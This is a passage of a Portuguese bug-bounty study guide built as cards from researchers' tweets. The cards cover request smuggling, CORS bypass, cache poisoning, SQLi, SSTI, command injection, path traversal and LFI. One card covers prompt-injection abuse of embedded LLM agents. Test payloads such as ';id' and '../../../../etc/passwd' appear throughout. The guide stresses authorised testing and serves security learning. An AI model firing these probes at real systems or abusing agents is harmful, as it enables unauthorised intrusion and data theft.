**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 05/11/2026 — post](https://x.com/yogsec/status/2118422682811408618)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: HTTP Request Smuggling. Look for front-end/back-end setups (CDN, reverse proxy). Test payload: send conflicting Content-Length and Transfer-Encoding: chunked headers. If desync occurs -> request smuggling…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 679. CORS Misconfig. Weak Origin validation can be bypassed with origins like domain.com.attacker.com. Always test 

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@kassem_S94 — 03/02/2026 — post](https://x.com/kassem_S94/status/2018620911897944151)

*Resumo fiel do post:* @kassem_S94: Bug Bounty Tip: CORS Misconfig. Weak Origin validation can be bypassed with origins like domain.com.attacker.com. Always test CORS misconfigs.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 684. Filtro Burp/Bambda: mostre só respostas com X-Cache: hit — inventário rápido do que a borda realmente cacheia

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** Sem oráculo de HIT, deception/poisoning é chute. O filtro isola o subconjunto cacheado. Distinta de 197943 (ler headers manualmente num EP): aqui o mecanismo é o filtro contínuo no histórico.

**Quando se aplica.** Quando há muitas respostas e você caça cache.

**Como validar em alvo autorizado ou laboratório.** 1) Ative o filter. 2) Navegue autenticado. 3) Liste os HITs. 4) Nesses paths, teste deception/poisoning com canário.

**Exemplo hipotético.** Hipótese: só /api/me e /cart aparecem como HIT — são os candidatos.

**Evidência e critério de sucesso.** A lista filtrada e um teste autorizado.

**Armadilha e falso positivo.** Ausência de X-Cache não prova ausência de cache (outros headers).

**Fonte no X.** [@albinowax — 25/10/2024 — post](https://x.com/albinowax/status/1849794101379502270)

*Resumo fiel do post:* @albinowax: para exibir respostas que vieram de cache server-side (Varnish/Cloudfront), use o filter bambda: headerValue("X-Cache").toLowerCase().contains("hit").

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 685. Content-Type controlável em net/http (Ruby) → header injection → request smuggling de segunda ordem

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** Um header injection em cliente HTTP server-side transforma um input de app em smuggling no hop seguinte. Distinta de smuggling clássico cliente→proxy (673): aqui o smuggling nasce num cliente Ruby interno a partir de um campo da app.

**Quando se aplica.** Apps Ruby que encaminham Content-Type/user input a net/http.

**Como validar em alvo autorizado ou laboratório.** 1) Ache um campo refletido em Content-Type de um fetch server-side. 2) Em lab, injete CRLF/headers. 3) Prove o desync com canário. 4) Não ataque infra alheia.

**Exemplo hipotético.** Hipótese: upload com Content-Type: a/b\r\nTransfer-Encoding: chunked altera o request interno.

**Evidência e critério de sucesso.** O campo e o desync em lab.

**Armadilha e falso positivo.** Wontfix ≠ autoriza explorar produção sem escopo.

**Fonte no X.** [@albinowax — 04/02/2022 — post](https://x.com/albinowax/status/1489552149671563268)

*Resumo fiel do post:* @albinowax: Ruby wontfix'd header injection em net/http; com Content-Type controlável pelo usuário, dá para disparar second-order request smuggling.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 699. Cache poisoning “não reproduz”? Compare DevTools×Logger++ — cache-buster estático do Param Miner ou Accept-Encoding na chave

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** Falsos negativos de poisoning vêm do seu próprio tooling alterar a chave de cache. O diff DevTools vs Logger++ revela o header/param extra. Distinta de Param Miner path-buster (656) e de X-Forwarded-Prefix (655): aqui o objeto é o debug do próprio setup de teste.

**Quando se aplica.** Quando o PoC de poisoning falha após um hit aparente.

**Como validar em alvo autorizado ou laboratório.** 1) Capture o request “da vítima” nos dois lugares. 2) Diff headers/query. 3) Desligue cache-buster estático; alinhe Accept-Encoding. 4) Reteste.

**Exemplo hipotético.** Hipótese: Logger++ mostra ?cb=1 em todo request — a chave nunca colide com a da vítima real.

**Evidência e critério de sucesso.** O diff e o PoC após o ajuste.

**Armadilha e falso positivo.** Culpar o alvo sem auditar o proxy é perda de tempo.

**Fonte no X.** [@albinowax — 12/01/2021 — post](https://x.com/albinowax/status/1348941899378417664)

*Resumo fiel do post:* @albinowax: compare o request da vítima no DevTools e no Logger++. Duas causas comuns: Param Miner configurado para adicionar cache-buster estático, e o header Accept-Encoding estar na cache key.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## Injeção e parsers

### 636. Injeção de segunda ordem: o input "seguro" no signup explode depois em admin, PDF, log ou e-mail

**Categoria:** Injeção e parsers

**Princípio e por que importa.** A sanitização na entrada não cobre o sink tardio. O bug aparece quando outro componente reinterpreta o valor. Distinta de XSS stored clássico: o leitor rastreia o dado através de um pipeline e testa o sink secundário, não a reflexão imediata.

**Quando se aplica.** Campos persistidos (username, address, ticket) reutilizados em outros módulos.

**Como validar em alvo autorizado ou laboratório.** 1) Grave um canário no campo. 2) Acione admin/PDF/export/e-mail que leem esse campo. 3) Veja se o canário quebra query/HTML/template. 4) Só dados seus.

**Exemplo hipotético.** Hipótese: username com aspas quebra o CSV admin e altera colunas — prova second-order sem dump.

**Evidência e critério de sucesso.** O valor gravado e o sink secundário.

**Armadilha e falso positivo.** Não use payloads destrutivos em filas de produção.

**Fonte no X.** [@whotfbunny — 23/08/2026 — post](https://x.com/whotfbunny/status/2091574604104073597)

*Resumo fiel do post:* @whotfbunny: caçe second-order injection — não teste só onde o input entra; siga onde é usado depois (admin, PDF/relatório, logs, e-mails, busca interna).

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 641. SQLi: DBs diferem em concatenação e comentários (MSSQL + / -- ; MySQL || / # ; Oracle || / --)

**Categoria:** Injeção e parsers

**Princípio e por que importa.** O dialeto muda o oráculo. Um payload MySQL em MSSQL é falso negativo. Distinta de oráculos 287–289: aqui o eixo é a escolha do dialeto/concat, não o !!0.

**Quando se aplica.** Quando há erro SQL ou blind e o motor é desconhecido.

**Como validar em alvo autorizado ou laboratório.** 1) Identifique o dialeto (erro, stack, fingerprint). 2) Use a concat/comment do post. 3) Canário inofensivo. 4) Lab/autorizado.

**Exemplo hipotético.** Hipótese: ' || 'x' # atrasa a query MySQL 3s no seu registro.

**Evidência e critério de sucesso.** O dialeto inferido e o timing/erro.

**Armadilha e falso positivo.** Não rode stacked destrutivo.

**Fonte no X.** [@InonShkedy — 17/07/2021 — post](https://x.com/InonShkedy/status/1416431258268221441)

*Resumo fiel do post:* @InonShkedy (TIP 17/31): testando SQLi, lembre que DBs diferem — sobretudo concatenação e comentários. MSSQL: abc' + 'def -- ; MySQL: 'abc' || 'def' # ; Oracle: abc' || 'def' --. /*comments*/ costuma falhar dentro da injeção.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 643. -Tip 6/31- #bugbountytip

**Categoria:** Injeção e parsers

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@InonShkedy — 06/07/2021 — post](https://x.com/InonShkedy/status/1412433436829179916)

*Resumo fiel do post:* @InonShkedy: -Tip 6/31- #bugbountytip SQLi --> RCE [2/2] Always look for customized stored producers that were written by DBAs.  The producers might use dangerous PLSQL/T-SQL funcs, that your SQL payload can't access directly

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 663. SSTI via Payload Fuzzing. Look for reflected input in templates, PDF generators, email renderers, params like 

**Categoria:** Injeção e parsers

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 21/10/2026 — post](https://x.com/yogsec/status/2112974603790528984)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: SSTI via Payload Fuzzing. Look for reflected input in templates, PDF generators, email renderers, params like ?name=, ?message=. Test payload: {{7*7}}. If the response shows 49, it may indicate SSTI then…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 666. Command Injection via Payload Fuzzing. Look for ping/traceroute tools, file converters, params like ?host=, ?i

**Categoria:** Injeção e parsers

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 21/10/2026 — post](https://x.com/yogsec/status/2112802760085410102)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: Command Injection via Payload Fuzzing. Look for ping/traceroute tools, file converters, params like ?host=, ?ip=, ?cmd=. Test payload: ;id. If command output appears in the response, it may indicate Comma…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 668. Path Traversal via File Signals. Look for file download/read params like ?file=, ?path=, ?doc=, and image/repo

**Categoria:** Injeção e parsers

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 19/10/2026 — post](https://x.com/yogsec/status/2112366143671619902)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: Path Traversal via File Signals. Look for file download/read params like ?file=, ?path=, ?doc=, and image/report export endpoints. Test payload: ../../../../etc/passwd - leaked file contents or changed re…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 669. LFI via Payload Fuzzing. Look for file params like ?file=, ?page=, ?template=, and download endpoints. Test pa

**Categoria:** Injeção e parsers

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 19/10/2026 — post](https://x.com/yogsec/status/2112293655163842583)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: LFI via Payload Fuzzing. Look for file params like ?file=, ?page=, ?template=, and download endpoints. Test payload: ../../../../etc/passwd. If file contents are reflected, it may indicate Local File Incl…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 689. Ache "Option 1) … Option 2) …" em respostas — sinal de LLM/agente com menu explorável (prompt injection de fluxo)

**Categoria:** Injeção e parsers

**Princípio e por que importa.** Agentes/LLM embutidos vazam menus de opções em texto. Esse padrão denuncia um fluxo conduzido por prompt, alvo clássico de prompt injection / abuse de ferramenta. Tese nova no corpus: o oráculo é o regex do menu numerado, não um sink web clássico.

**Quando se aplica.** Apps com assistentes, copilots, triage bots.

**Como validar em alvo autorizado ou laboratório.** 1) Varra respostas/WebSocket por Option N). 2) Se achar, mapeie as ferramentas expostas. 3) Teste só ações inofensivas autorizadas. 4) Relate o canal.

**Exemplo hipotético.** Hipótese: o chat devolve "Option 1) Export all users"; pedir a opção na sua sessão dispara um export.

**Evidência e critério de sucesso.** O trecho Option N) e a ação resultante na sua conta.

**Armadilha e falso positivo.** Não force o agente a exfiltrar dados de terceiros.

**Fonte no X.** [@damian_89_ — 21/07/2025 — post](https://x.com/damian_89_/status/1947255006266048617)

*Resumo fiel do post:* @damian_89_: tip 2025 — busque no sistema (automatizado) ocorrências de "Option 1) ... \n Option 2) ..."; se você sabe, você sabe.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## Índice de fontes deste volume

- **601.** [@NitinGavhane_ — 24/08/2026 — post](https://x.com/NitinGavhane_/status/2091994543973654941) — 24/08/2026 18:02 (America/Fortaleza)
- **602.** [@NitinGavhane_ — 25/08/2026 — post](https://x.com/NitinGavhane_/status/2092203073586540731) — 25/08/2026 07:50 (America/Fortaleza)
- **603.** [@NitinGavhane_ — 25/08/2026 — post](https://x.com/NitinGavhane_/status/2092354981416612341) — 25/08/2026 17:54 (America/Fortaleza)
- **604.** [@NitinGavhane_ — 26/08/2026 — post](https://x.com/NitinGavhane_/status/2092722264118886572) — 26/08/2026 18:14 (America/Fortaleza)
- **605.** [@NitinGavhane_ — 27/08/2026 — post](https://x.com/NitinGavhane_/status/2092856562146783632) — 27/08/2026 03:07 (America/Fortaleza)
- **606.** [@NitinGavhane_ — 28/08/2026 — post](https://x.com/NitinGavhane_/status/2093423082950238702) — 28/08/2026 16:38 (America/Fortaleza)
- **607.** [@NitinGavhane_ — 29/08/2026 — post](https://x.com/NitinGavhane_/status/2093782257798635599) — 29/08/2026 16:26 (America/Fortaleza)
- **608.** [@NitinGavhane_ — 30/08/2026 — post](https://x.com/NitinGavhane_/status/2094169511020945473) — 30/08/2026 18:04 (America/Fortaleza)
- **609.** [@NitinGavhane_ — 01/09/2026 — post](https://x.com/NitinGavhane_/status/2094858045369262505) — 01/09/2026 15:40 (America/Fortaleza)
- **610.** [@NitinGavhane_ — 03/09/2026 — post](https://x.com/NitinGavhane_/status/2095590832338604108) — 03/09/2026 16:12 (America/Fortaleza)
- **611.** [@NitinGavhane_ — 07/09/2026 — post](https://x.com/NitinGavhane_/status/2097052007337222412) — 07/09/2026 16:58 (America/Fortaleza)
- **612.** [@NitinGavhane_ — 08/09/2026 — post](https://x.com/NitinGavhane_/status/2097490379541291021) — 08/09/2026 22:00 (America/Fortaleza)
- **613.** [@NitinGavhane_ — 11/09/2026 — post](https://x.com/NitinGavhane_/status/2098503367270273304) — 11/09/2026 17:06 (America/Fortaleza)
- **614.** [@NitinGavhane_ — 12/09/2026 — post](https://x.com/NitinGavhane_/status/2098844124401307742) — 12/09/2026 15:40 (America/Fortaleza)
- **615.** [@NitinGavhane_ — 13/09/2026 — post](https://x.com/NitinGavhane_/status/2099257575829336210) — 13/09/2026 19:03 (America/Fortaleza)
- **616.** [@NitinGavhane_ — 15/09/2026 — post](https://x.com/NitinGavhane_/status/2099741575089963080) — 15/09/2026 03:06 (America/Fortaleza)
- **617.** [@NitinGavhane_ — 16/09/2026 — post](https://x.com/NitinGavhane_/status/2100322176541040955) — 16/09/2026 17:33 (America/Fortaleza)
- **618.** [@NitinGavhane_ — 19/09/2026 — post](https://x.com/NitinGavhane_/status/2101189964381733156) — 19/09/2026 03:01 (America/Fortaleza)
- **619.** [@NitinGavhane_ — 19/09/2026 — post](https://x.com/NitinGavhane_/status/2101402058163368388) — 19/09/2026 17:04 (America/Fortaleza)
- **620.** [@NitinGavhane_ — 24/09/2026 — post](https://x.com/NitinGavhane_/status/2103002022438146305) — 24/09/2026 03:02 (America/Fortaleza)
- **621.** [@NitinGavhane_ — 26/09/2026 — post](https://x.com/NitinGavhane_/status/2103719692317978916) — 26/09/2026 02:33 (America/Fortaleza)
- **622.** [@NitinGavhane_ — 27/09/2026 — post](https://x.com/NitinGavhane_/status/2104087236031685102) — 27/09/2026 02:54 (America/Fortaleza)
- **623.** [@NitinGavhane_ — 01/10/2026 — post](https://x.com/NitinGavhane_/status/2105496347512348727) — 01/10/2026 00:13 (America/Fortaleza)
- **624.** [@NitinGavhane_ — 02/10/2026 — post](https://x.com/NitinGavhane_/status/2105885188970647705) — 02/10/2026 01:58 (America/Fortaleza)
- **625.** [@NitinGavhane_ — 03/10/2026 — post](https://x.com/NitinGavhane_/status/2106221995830706528) — 03/10/2026 00:17 (America/Fortaleza)
- **626.** [@NitinGavhane_ — 05/10/2026 — post](https://x.com/NitinGavhane_/status/2106979491117781365) — 05/10/2026 02:27 (America/Fortaleza)
- **627.** [@NitinGavhane_ — 06/10/2026 — post](https://x.com/NitinGavhane_/status/2107328795732815928) — 06/10/2026 01:35 (America/Fortaleza)
- **628.** [@NitinGavhane_ — 08/10/2026 — post](https://x.com/NitinGavhane_/status/2108080475529248906) — 08/10/2026 03:22 (America/Fortaleza)
- **629.** [@NitinGavhane_ — 16/10/2026 — post](https://x.com/NitinGavhane_/status/2111016526698688878) — 16/10/2026 05:48 (America/Fortaleza)
- **630.** [@NitinGavhane_ — 19/10/2026 — post](https://x.com/NitinGavhane_/status/2112046102027571558) — 19/10/2026 02:00 (America/Fortaleza)
- **631.** [@NitinGavhane_ — 24/10/2026 — post](https://x.com/NitinGavhane_/status/2113908921371075024) — 24/10/2026 05:22 (America/Fortaleza)
- **632.** [@NitinGavhane_ — 31/10/2026 — post](https://x.com/NitinGavhane_/status/2116490092764131787) — 31/10/2026 08:18 (America/Fortaleza)
- **633.** [@whotfbunny — 08/10/2026 — post](https://x.com/whotfbunny/status/2108153102851539031) — 08/10/2026 08:10 (America/Fortaleza)
- **634.** [@whotfbunny — 06/08/2026 — post](https://x.com/whotfbunny/status/2085411806844260513) — 06/08/2026 14:04 (America/Fortaleza)
- **635.** [@whotfbunny — 16/07/2026 — post](https://x.com/whotfbunny/status/2077633781150961797) — 16/07/2026 02:57 (America/Fortaleza)
- **636.** [@whotfbunny — 23/08/2026 — post](https://x.com/whotfbunny/status/2091574604104073597) — 23/08/2026 14:13 (America/Fortaleza)
- **637.** [@darkshadow2bd — 18/10/2025 — post](https://x.com/darkshadow2bd/status/1979432305119948957) — 18/10/2025 03:20 (America/Fortaleza)
- **638.** [@CyberMehul — 15/12/2024 — post](https://x.com/CyberMehul/status/1868357857592398126) — 15/12/2024 15:10 (America/Fortaleza)
- **639.** [@InonShkedy — 24/07/2021 — post](https://x.com/InonShkedy/status/1418930621473345542) — 24/07/2021 10:46 (America/Fortaleza)
- **640.** [@InonShkedy — 24/07/2021 — post](https://x.com/InonShkedy/status/1418788645990019074) — 24/07/2021 01:22 (America/Fortaleza)
- **641.** [@InonShkedy — 17/07/2021 — post](https://x.com/InonShkedy/status/1416431258268221441) — 17/07/2021 13:15 (America/Fortaleza)
- **642.** [@InonShkedy — 13/07/2021 — post](https://x.com/InonShkedy/status/1414966799574126600) — 13/07/2021 12:15 (America/Fortaleza)
- **643.** [@InonShkedy — 06/07/2021 — post](https://x.com/InonShkedy/status/1412433436829179916) — 06/07/2021 12:29 (America/Fortaleza)
- **644.** [@InonShkedy — 29/07/2021 — post](https://x.com/InonShkedy/status/1420769080861249537) — 29/07/2021 12:32 (America/Fortaleza)
- **645.** [@InonShkedy — 18/07/2021 — post](https://x.com/InonShkedy/status/1416934633892159496) — 18/07/2021 22:35 (America/Fortaleza)
- **646.** [@InonShkedy — 03/06/2023 — post](https://x.com/InonShkedy/status/1664980562132492290) — 03/06/2023 10:01 (America/Fortaleza)
- **647.** [@InonShkedy — 05/06/2023 — post](https://x.com/InonShkedy/status/1665566198241583105) — 05/06/2023 00:48 (America/Fortaleza)
- **648.** [@InonShkedy — 25/06/2023 — post](https://x.com/InonShkedy/status/1672969409504092160) — 25/06/2023 11:06 (America/Fortaleza)
- **649.** [@InonShkedy — 25/06/2023 — post](https://x.com/InonShkedy/status/1672969546209034244) — 25/06/2023 11:06 (America/Fortaleza)
- **650.** [@InonShkedy — 17/06/2023 — post](https://x.com/InonShkedy/status/1670053000822267906) — 17/06/2023 09:57 (America/Fortaleza)
- **651.** [@NinadMishra5 — 18/07/2023 — post](https://x.com/NinadMishra5/status/1681357162000572416) — 18/07/2023 14:36 (America/Fortaleza)
- **652.** [@Rhynorater — 30/03/2018 — post](https://x.com/Rhynorater/status/979715443303833600) — 30/03/2018 10:42 (America/Fortaleza)
- **653.** [@Rhynorater — 01/05/2018 — post](https://x.com/Rhynorater/status/991326399284826112) — 01/05/2018 11:40 (America/Fortaleza)
- **654.** [@albinowax — 01/11/2017 — post](https://x.com/albinowax/status/925743148600647680) — 01/11/2017 12:15 (America/Fortaleza)
- **655.** [@albinowax — 25/11/2021 — post](https://x.com/albinowax/status/1463887316011913221) — 25/11/2021 12:08 (America/Fortaleza)
- **656.** [@albinowax — 29/04/2021 — post](https://x.com/albinowax/status/1387765556011483145) — 29/04/2021 10:47 (America/Fortaleza)
- **657.** [@BRuteLogic — 01/06/2022 — post](https://x.com/BRuteLogic/status/1531997433244393474) — 01/06/2022 10:53 (America/Fortaleza)
- **658.** [@BRuteLogic — 11/08/2021 — post](https://x.com/BRuteLogic/status/1425464987603046400) — 11/08/2021 11:31 (America/Fortaleza)
- **659.** [@4osp3l — 08/11/2024 — post](https://x.com/4osp3l/status/1854963419234840659) — 08/11/2024 16:05 (America/Fortaleza)
- **660.** [@intigriti — 28/08/2024 — post](https://x.com/intigriti/status/1828720433744503283) — 28/08/2024 06:05 (America/Fortaleza)
- **661.** [@yogsec — 02/11/2026 — post](https://x.com/yogsec/status/2117207759255200138) — 02/11/2026 07:50 (America/Fortaleza)
- **662.** [@yogsec — 04/11/2026 — post](https://x.com/yogsec/status/2117999017389105267) — 04/11/2026 12:14 (America/Fortaleza)
- **663.** [@yogsec — 21/10/2026 — post](https://x.com/yogsec/status/2112974603790528984) — 21/10/2026 15:29 (America/Fortaleza)
- **664.** [@yogsec — 21/10/2026 — post](https://x.com/yogsec/status/2112934539916087405) — 21/10/2026 12:50 (America/Fortaleza)
- **665.** [@yogsec — 21/10/2026 — post](https://x.com/yogsec/status/2112912171038286299) — 21/10/2026 11:21 (America/Fortaleza)
- **666.** [@yogsec — 21/10/2026 — post](https://x.com/yogsec/status/2112802760085410102) — 21/10/2026 04:06 (America/Fortaleza)
- **667.** [@yogsec — 21/10/2026 — post](https://x.com/yogsec/status/2112775562980987214) — 21/10/2026 02:18 (America/Fortaleza)
- **668.** [@yogsec — 19/10/2026 — post](https://x.com/yogsec/status/2112366143671619902) — 19/10/2026 23:11 (America/Fortaleza)
- **669.** [@yogsec — 19/10/2026 — post](https://x.com/yogsec/status/2112293655163842583) — 19/10/2026 18:23 (America/Fortaleza)
- **670.** [@yogsec — 19/10/2026 — post](https://x.com/yogsec/status/2112292237254246878) — 19/10/2026 18:18 (America/Fortaleza)
- **671.** [@yogsec — 19/10/2026 — post](https://x.com/yogsec/status/2112219343992099310) — 19/10/2026 13:28 (America/Fortaleza)
- **672.** [@yogsec — 17/10/2026 — post](https://x.com/yogsec/status/2111298301941444943) — 17/10/2026 00:28 (America/Fortaleza)
- **673.** [@yogsec — 05/11/2026 — post](https://x.com/yogsec/status/2118422682811408618) — 05/11/2026 16:18 (America/Fortaleza)
- **674.** [@yogsec — 24/10/2026 — post](https://x.com/yogsec/status/2113939513341091926) — 24/10/2026 07:23 (America/Fortaleza)
- **675.** [@yogsec — 25/10/2026 — post](https://x.com/yogsec/status/2114393765716885922) — 25/10/2026 13:28 (America/Fortaleza)
- **676.** [@viehgroup — 03/07/2026 — post](https://x.com/viehgroup/status/2073020609454596398) — 03/07/2026 09:26 (America/Fortaleza)
- **677.** [@rootxvishal — 07/06/2026 — post](https://x.com/rootxvishal/status/2063527097415655493) — 07/06/2026 04:42 (America/Fortaleza)
- **678.** [@Bug_Breakdown — 16/09/2026 — post](https://x.com/Bug_Breakdown/status/2100182499775463799) — 16/09/2026 08:18 (America/Fortaleza)
- **679.** [@kassem_S94 — 03/02/2026 — post](https://x.com/kassem_S94/status/2018620911897944151) — 03/02/2026 06:41 (America/Fortaleza)
- **680.** [@viehgroup — 24/07/2026 — post](https://x.com/viehgroup/status/2080602869812654286) — 24/07/2026 07:35 (America/Fortaleza)
